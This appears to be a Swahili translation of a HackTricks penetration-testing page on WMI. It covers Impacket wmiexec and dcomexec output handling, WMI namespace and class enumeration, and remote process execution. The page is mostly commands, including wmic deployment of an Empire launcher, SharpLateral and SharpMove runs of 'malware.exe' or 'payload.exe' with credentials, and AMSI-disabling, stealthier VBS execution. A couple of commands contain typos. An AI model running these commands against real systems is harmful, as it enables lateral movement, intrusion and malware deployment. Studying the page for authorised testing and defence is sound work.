# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Jinsi Inavyofanya Kazi

Michakato inaweza kufunguliwa kwenye kompyuta ambako jina la mtumiaji na aidha nenosiri au hash vinajulikana, kwa kutumia WMI. Wmiexec hutumia WMI kutekeleza amri, na hivyo kutoa uzoefu wa shell unaoingiliana kwa kiasi.

**dcomexec.py:** Kwa kutumia endpoints tofauti za DCOM, hati hii hutoa shell inayoingiliana kwa kiasi, inayofanana na `wmiexec.py`. Thamani iliyochaguliwa ya `-object` huchagua endpoint; vitu vinavyotumika ni pamoja na `MMC20.Application`, `ShellWindows`, na `ShellBrowserWindow`, huku cha mwisho kikitoa mbinu ya Shell Browser Window iliyoangaziwa katika maelezo ya awali.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Upokeaji wa matokeo ya WMI wa Impacket

`wmiexec.py` huita `Win32_Process.Create` kupitia DCOM/WMI kwa kutumia akaunti ya msimamizi iliyotolewa. Kwa chaguomsingi, huelekeza stdout na stderr kwenye faili ya muda ambayo jina lake huanza na `__` ikifuatiwa na muhuri wa muda, katika share ya `ADMIN$` ya kompyuta lengwa; huisoma kupitia SMB, kisha huifuta. Kwa hiyo, upokeaji wa matokeo unahitaji ufikiaji wa DCOM pamoja na share ambayo mchakato wa mbali unaweza kuiandikia na ambayo inaweza kusomwa kupitia SMB. Chaguo la `-share` huchagua share nyingine ya matokeo; `-nooutput` hutekeleza bila kuunda muunganisho wa SMB wala kupokea matokeo.<sup>[[4]](#references)</sup>

Kwa hiyo, faili ya `__` inayoonekana kwenye `ADMIN$` inaweza kuwa kisanii cha muda cha matokeo ya amri badala ya faili tekelezi iliyowekwa hapo awali.<sup>[[4]](#references)[[5]](#references)</sup> Kisa kilichoripotiwa kilitumia kando [thamani za Windows Registry kwa ajili ya kuhifadhi na kurejesha data](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) kwa amri zilizotekelezwa kupitia DCOM/CIM; hiyo si njia chaguomsingi ya `wmiexec.py` ya kutoa matokeo kupitia SMB.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Misingi ya WMI

### <span class="translation-source-anchor" id="namespace"></span>Nafasi za majina

Ikiwa imepangwa katika mpangilio wa ngazi za mtindo wa saraka, kontena la ngazi ya juu la WMI ni \root, ambapo saraka za ziada, zinazoitwa nafasi za majina, hupangwa.<sup>[[1]](#references)</sup>
Amri za kuorodhesha nafasi za majina:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Madarasa ndani ya namespace yanaweza kuorodheshwa kwa kutumia:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Madarasa**

Kujua jina la darasa la WMI, kama vile win32_process, na namespace linamopatikana ni muhimu kwa operesheni yoyote ya WMI.
Amri za kuorodhesha madarasa yanayoanza na `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Kuita darasa:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Mbinu

Mbinu, ambazo ni kitendakazi kimoja au zaidi vinavyoweza kutekelezwa vya madarasa ya WMI, zinaweza kutekelezwa.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Uorodheshaji wa WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Hali ya Huduma ya WMI

Amri za kuthibitisha kama huduma ya WMI inafanya kazi:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Taarifa za Mfumo na Michakato

Kukusanya taarifa za mfumo na michakato kupitia WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Kwa washambuliaji, WMI ni zana yenye nguvu ya kuorodhesha data nyeti kuhusu mifumo au vikoa.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Kuuliza WMI kwa mbali ili kupata taarifa mahususi, kama vile wasimamizi wa ndani au watumiaji walioingia, kunawezekana kwa kuunda amri kwa uangalifu.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Kuuliza WMI kwa Mbinu ya Mwongozo kwa Mbali**

Kutambua kwa siri wasimamizi wa ndani kwenye mashine ya mbali na watumiaji walioingia kunaweza kufanywa kupitia hoja mahususi za WMI. `wmic` pia inasaidia kusoma kutoka kwenye faili ya maandishi ili kutekeleza amri kwenye nodi nyingi kwa wakati mmoja.<sup>[[1]](#references)</sup>

Ili kutekeleza mchakato kwa mbali kupitia WMI, kama vile kupeleka wakala wa Empire, muundo ufuatao wa amri hutumiwa, na utekelezaji wenye mafanikio huonyeshwa kwa thamani ya kurudishwa ya "0":<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Mchakato huu unaonyesha uwezo wa WMI wa kutekeleza amri kwa mbali na kuorodhesha mifumo, ukisisitiza manufaa yake kwa usimamizi wa mifumo na upimaji wa kupenya.

## <span class="translation-source-anchor" id="automatic-tools"></span>Zana za Kiotomatiki

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Unaweza pia kutumia **`wmiexec` ya Impacket**.


## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kutumia Vitambulisho Kumiliki Kompyuta za Windows - Sehemu ya 3 (WMI na WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Mwongozo wa Wanaoanza wa Zana za Impacket, Sehemu ya 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM Yashambulia Shule za Ulaya](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
